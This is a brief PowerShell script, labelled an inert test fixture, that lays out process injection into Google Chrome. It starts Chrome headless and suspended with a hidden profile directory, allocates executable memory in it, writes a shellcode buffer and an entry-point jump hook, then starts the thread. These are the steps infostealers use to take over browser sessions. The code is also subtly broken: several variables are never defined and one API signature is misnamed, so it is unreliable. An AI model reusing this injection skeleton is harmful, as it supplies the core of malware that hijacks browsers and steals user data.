# Inert fixture: no payload bytes; the blob decodes to the text "inert".
$sig = @'
[DllImport("kernel32.dll")] public static extern bool CreateProcessW(string a, string c, IntPtr p, IntPtr t, bool i, uint f, IntPtr e, string d, ref STARTUPINFO s, out PROCESS_INFORMATION o);
[DllImport("kernel32.dll")] public static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr a, UIntPtr s, uint t, uint p);
[DllImport("kernel32.dll")] public static extern bool WriteProcessMemory(IntPtr h, IntPtr a, byte[] b, UIntPtr s, out UIntPtr w);
[DllImport("kernel32.dll")] public static extern bool ReadProcessMemory(IntPtr h, IntPtr a, byte[] b, UIntPtr s, out UIntPtr r);
[DllImport("kernel32.dll")] public static extern uint CreateRemoteThread(IntPtr t);
'@
$b = "$env:ProgramFiles\Google\Chrome\Application\chrome.exe"
$p = "$env:LOCALAPPDATA\Microsoft\Windows\Explorer\b0"
$cmd = "`"$b`" --headless=new --user-data-dir=`"$p`" about:blank"
$z = [Convert]::FromBase64String('aW5lcnQ=')
$g = New-Object IO.Compression.GZipStream((New-Object IO.MemoryStream(,$z)), [IO.Compression.CompressionMode]::Decompress)
[W.K]::CreateProcessW($b, $cmd, 0, 0, $false, 0x4, 0, $null, [ref]$si, [ref]$pi)
$r = [W.K]::VirtualAllocEx($pi.hProcess, 0, $sc.Length, 0x3000, 0x40)
[W.K]::WriteProcessMemory($pi.hProcess, $r, $sc, $sc.Length, [ref]$n)
[W.K]::WriteProcessMemory($pi.hProcess, $entry, $jmp, 14, [ref]$n)
[W.K]::CreateRemoteThread($pi.hThread)
